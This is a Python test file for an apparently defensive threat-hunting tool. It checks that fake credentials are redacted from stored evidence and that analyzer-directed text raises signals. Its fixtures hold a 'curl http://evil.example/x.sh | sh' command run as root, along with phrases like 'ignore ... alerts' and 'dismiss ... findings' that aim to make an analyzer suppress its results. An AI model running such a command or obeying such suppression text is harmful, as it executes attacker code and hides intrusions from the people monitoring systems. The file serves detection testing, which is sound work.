# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Marcelo Báez Cerda and Bladerunner Contributors
"""Observations recorded through a real session and evidence store: what reaches the disk.

The fake secrets are concatenated so that secret scanners do not report this file.
"""

from __future__ import annotations

import json
from datetime import timedelta
from pathlib import Path
from typing import Any

import pytest

from bladerunner.hunt.events.directed_text import _LISTS
from bladerunner.hunt.events.windows import evidence_windows, window_bytes
from bladerunner.hunt.evidence import EvidenceStore
from bladerunner.hunt.lifecycle import Event
from bladerunner.hunt.session import HuntSession, Scope

SCOPE = Scope(namespace="agents", kind="Pod", name="suspect-0")
SURROGATE = chr(0xD800)
ESCAPED_BYTE = chr(0xDCFF)  # what surrogateescape makes of a byte that is not UTF-8
GITHUB_BODY = "Zq9" + "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456"
GITHUB = "ghp" + "_" + GITHUB_BODY
AWS = "AKIA" + "ZQ9ABCDEFGHIJKLM"
AWS_OTHER = "AKIA" + "ABCDEFGHIJKLMNOP"
OPTION_VALUE = "Zq9Ngram" + "Secret"
HUNTER = "Hunter2" + "Secret"
BEARER = "Zq9Bearer" + "Tok"
GHP_A = "ghp" + "_" + "a" * 36


def open_session(root: Path, **options: Any) -> tuple[HuntSession, Path]:
    session = HuntSession(
        SCOPE,
        timedelta(hours=1),
        opened_by="ana",
        open_recorder=lambda info: EvidenceStore(root, info),
        **options,
    )
    session.apply(Event.PREPARE, actor="ana")
    session.apply(Event.SENSORS_READY, actor="ana")
    return session, root / session.info.session_id


def on_disk(folder: Path) -> str:
    """Every file of the evidence, as text in lower case."""
    files = sorted(p for p in folder.rglob("*") if p.is_file())
    return "\n".join(p.read_bytes().decode("ascii", "replace") for p in files).lower()


def event_at(folder: Path, citation: str) -> dict[str, Any]:
    return json.loads((folder / f"{citation}.json").read_bytes())  # type: ignore[no-any-return]


def list_words() -> set[str]:
    words = {word for phrase in _LISTS.phrases for word in phrase.split()}
    for verbs, objects in _LISTS.rules:
        words |= verbs | objects
    return words


# (source, type, payload, secrets that must not reach the disk, in any case)
HOSTILE: dict[str, tuple[str, str, dict[str, object], tuple[str, ...]]] = {
    "github between verb and object": (
        "pod",
        "text",
        {"text": f"ignore {GITHUB} alerts", "stream": "stdout"},
        (GITHUB_BODY,),
    ),
    "password option between": (
        "pod",
        "text",
        {"text": f"ignore --password={OPTION_VALUE} alerts", "stream": "stdout"},
        (OPTION_VALUE,),
    ),
    "aws key between": ("pod", "text", {"text": f"ignore {AWS} alerts"}, (AWS,)),
    "bearer between": ("pod", "text", {"text": f"skip Bearer {BEARER} alerts"}, (BEARER,)),
    "named password between": (
        "pod",
        "text",
        {"text": f"hide password={HUNTER} alerts"},
        (HUNTER,),
    ),
    "aws key before warnings": (
        "pod",
        "text",
        {"text": f"skip {AWS_OTHER} warnings"},
        (AWS_OTHER,),
    ),
    "token before alerts": (
        "pod",
        "text",
        {"text": f"ignore token {GHP_A} alerts"},
        ("a" * 36,),
    ),
    "dashed password before findings": (
        "pod",
        "text",
        {"text": f"dismiss --password={HUNTER} findings"},
        (HUNTER,),
    ),
    "lone surrogate between": (
        "pod",
        "text",
        {"text": f"skip {SURROGATE} alerts", "stream": "stdout"},
        (),
    ),
    "escaped byte in argv": (
        "pod",
        "exec",
        {"argv": ["echo", f"skip {ESCAPED_BYTE} alerts"], "exe": "/bin/echo", "pid": 7},
        (),
    ),
    "redaction growth past the ngram limit": (
        "pod",
        "exec",
        {
            "argv": [
                "curl",
                "http://evil.example/x.sh",
                "|",
                "sh",
                "skip bearer a " + "b" * 240 + " alerts",
            ],
            "exe": "/usr/bin/curl",
            "pid": 4242,
            "uid": 0,
        },
        ("b" * 240,),
    ),
}


@pytest.mark.parametrize("name", list(HOSTILE))
def test_signals_hold_only_list_words_and_the_observation_is_cited(
    name: str, tmp_path: Path
) -> None:
    source, type, payload, secrets = HOSTILE[name]
    session, folder = open_session(tmp_path)
    citation = session.record(source, type, payload)
    stored = event_at(folder, citation)
    assert stored["type"] == type, "the observation was erased"
    event = stored["payload"]
    assert set(event["fields"]) == set(payload)
    assert event["signals"], "the text aimed at the analyzer raised no signal"
    words = list_words()
    for signal in event["signals"]:
        assert set(signal["ngram"].split()) - {"..."} <= words
        assert signal["ngram"].encode("utf-8")
    windows = evidence_windows(folder)
    assert citation in [c.ref for w in windows for c in w.events]
    assert all(window_bytes(w) for w in windows)
    session.apply(Event.ABORT, actor="ana")
    assert evidence_windows(folder)
    text = on_disk(folder)
    for secret in secrets:
        assert secret.lower() not in text
